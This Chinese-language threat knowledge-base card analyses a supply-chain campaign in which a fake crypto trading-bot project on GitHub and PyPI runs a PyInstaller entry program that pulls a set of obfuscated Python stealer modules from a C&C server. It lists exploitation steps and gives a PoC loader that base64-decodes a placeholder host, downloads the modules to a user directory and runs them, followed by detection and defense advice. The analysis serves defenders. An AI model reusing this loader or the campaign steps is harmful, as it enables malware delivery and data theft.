---
id: cloud-cicd-fake-crypto-tool-github-pypi-staged-module-set-loader
title: 伪装加密货币交易工具的 GitHub 项目 + PyPI 包 + 假官网多渠道投毒：PyInstaller 入口按 base64 模块名单从 C&C 下载混淆 Python 模块集到用户目录后执行
type: scenario
domain: cloud
path: cloud/ci-cd
technique: fake-oss-project-pypi-staged-python-module-set-loader
tags:
- supply-chain
- pypi
- github
- pyinstaller
- python
- staged-loader
- malware-delivery
- ci-cd
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1132
  verified_at: '2026-12-13T07:56:13+08:00'
  notes: 已对照原文全文与28张截图核对；按图11/12修正macOS主控模块为MHTBot.py；未复现样本
url: /docs/cloud/ci-cd/cloud-cicd-fake-crypto-tool-github-pypi-staged-module-set-loader/
draft: false
kb_aliases:
- 伪装交易机器人项目投毒
- GitHub Release PyInstaller 投毒
- 运行期远程模块集加载
- base64 模块名单下载执行
- tmpcode 模块落地
---

## 一句话结论

攻击者把一个带有正常 README、标签、Release 与配套官网的"加密货币交易机器人"项目同时挂在 GitHub 和 PyPI 上分发：用户运行 PyInstaller 打包的入口程序后，入口先按 `platform.system()` 选择 Windows/macOS 分支，再由 helper 用 base64 解码硬编码的 C&C 基址与模块文件名列表，逐一下载到 `%LocalAppData%\tmpcode\`（macOS 为 `~/tmpcode/`）并启动下载回来的主控模块（Windows 为 `main.py`，macOS 为 `MHTBot.py`），由其通过反沙箱门控后执行窃密——恶意逻辑不在初始安装包里，而在运行期按名单从 C&C 拉取。

## 原理

- **三渠道互相背书**：GitHub 项目页（提交历史、Release、Star、标签）与独立官网把恶意包包装成活跃的开源交易工具，PyPI 官方源提供同名包，任一渠道被看到都会强化"正规项目"的印象；包被下架后 GitHub 与官网仍可继续分发。
- **PyInstaller 入口只做加载**：Release 中分发的是 PyInstaller 打包的 exe（IDA 字符串可见 `PYINSTALLER_STRICT_UNPACK_MODE` 等），入口 `main.py` 判断 `platform.system() == "Windows"` 时 `subprocess.run([python, helpers/basec_helper.py])`，Darwin 时运行 `base_helper.py`，自身不含窃密逻辑。
- **base64 拆掉静态特征**：helper 里 `encoded_base_key = base64("https://<C&C>/basec/")`、`encoded_licences = [base64("main.py"), ...]`，运行期才 `decode_base64()` 还原；包内没有明文域名与模块名，静态关键字扫描只能看到 base64 串。
- **模块名列表的意义**：攻击者把一个功能的实现拆成十几个 `.py`（主控、反沙箱、Telegram 打包、浏览器信息、扩展、钱包、截屏、关键词扫描、压缩上传等），按名单逐个 `requests.get(base_key + filename)` 下载；单个模块都很小且各自字符串混淆，便于替换与规避。
- **用户目录落地与接力执行**：`target_directory = os.path.expanduser('~\AppData\Local\tmpcode\')`（macOS `~/tmpcode/`），`os.makedirs(exist_ok=True)` 后写入，再由解释器执行下载到的主控模块（Windows `main.py`／macOS `MHTBot.py`）；该目录可写、不常被审计，且与安装包本体分离。
- **失败静默**：逐文件下载用 `try/except requests.exceptions.RequestException: pass`，缺哪个模块只影响对应功能，不放掉整个链。
- **为什么有效**：初始包体积小、无明文恶意特征、行为发生在运行期外部下载；PyPI/GitHub 双渠道降低单点下架的影响。

## 触发条件

- 用户从 GitHub Release 下载并运行伪装的 PyInstaller exe，或从 PyPI 安装同名包并触发入口；
- 主机可出网访问 C&C 基址，且能写用户目录（`%LocalAppData%`/`~`）；
- 下载的模块依赖的解释器可用（打包时用当前 `sys.executable` 或 `python_command`）；
- 下载的主控模块反沙箱门控通过（否则只播放诱饵动画，见关联卡）。

## 利用步骤

1. 建立外观正常的开源项目：README、标签、提交历史、Release 产物与配套官网互相引用，项目描述与代码保持"交易机器人"主题；
2. 在 PyPI 发布同名/相关包，入口逻辑与 Release 一致；
3. 入口按平台调用 helper；helper 内置 base64 编码的 C&C 基址与模块文件名列表，`os.path.expanduser` 构造落地目录并创建；
4. 遍历名单 `requests.get(base64(base_key) + filename)` 下载各模块写入落地目录；
5. 以当前解释器启动落地目录中的主控模块（Windows `main.py`／macOS `MHTBot.py`），由它完成反沙箱检查、数据收集与回传；
6. 后续更新只需替换 C&C 上的模块文件，无需重新发布包。

## PoC

结构示意（域名、名单为占位，不执行真实载荷）：

```python
import base64, os, subprocess, sys, requests

enc_base = base64.b64encode(b"https://<cc-host>/basec/").decode()
enc_names = [base64.b64encode(n.encode()).decode()
             for n in ("main.py", "security.py", "upd.py")]

d = os.path.expanduser("~\\AppData\\Local\\tmpcode\\")
os.makedirs(d, exist_ok=True)
base = base64.b64decode(enc_base).decode()
for name in map(lambda x: base64.b64decode(x).decode(), enc_names):
    try:
        r = requests.get(base + name, timeout=10)
        with open(os.path.join(d, name), "wb") as f:
            f.write(r.content)
    except requests.exceptions.RequestException:
        pass
subprocess.run([sys.executable, os.path.join(d, "main.py")])
```

## 变体与关联

- 安装期触发变体：`setup.py`/`cmdclass` 中 Fernet 解密后远程拉取见 [[cloud-cicd-pypi-fernet-encrypted-staged-loader]]；`setup.py` 末尾 base64 `exec` + 两阶段远程代码见 [[cloud-cicd-pypi-multiplerequests-setup-py-cstealer]]。
- GitHub 侧工具投毒变体：重建同名仓库并在入口/按钮事件植入下载器见 [[pentest-initial-access-github-trojanized-fud-crypter-tools]]；假冒安装包多组件平行释放见 [[pentest-initial-access-trojanized-script-editor-multicomponent-dropper]]。
- 模块集存放介质可换 GitHub raw、paste、对象存储、CDN；名单可改为配置下发；入口可换 PyInstaller onefile、Nuitka 或纯脚本。
- 边界：安装环境断网、出口白名单或禁止用户目录执行脚本时链断；PyPI 包被下架后若用户只从 PyPI 获取则失效，但 GitHub 渠道仍在。

## 检测与防御

- 检测：PyInstaller 入口进程在短时间内向同一域名发起成批 `.py` GET 并写入 `%LocalAppData%`/`~` 下的新目录，随后以 `sys.executable` 启动该目录中的脚本；`tmpcode` 一类非常规目录名出现 `.py` 集合。
- 检测：PyPI/GitHub 项目的入口代码出现 `base64.b64decode` + `requests.get` + `subprocess.run([sys.executable, ...])` 组合；释放的模块内出现 `chr(round(abs(...)))` 字符串表达式混淆（见关联卡）。
- 防御：企业侧禁止用户目录执行脚本（AppLocker/WDAC 规则）与限制出站；只安装已审 wheel 并校验哈希；对新建项目做仓库年龄/维护者/Release 产物信誉评估；监控 PyPI 包与仓库内容的一致性。
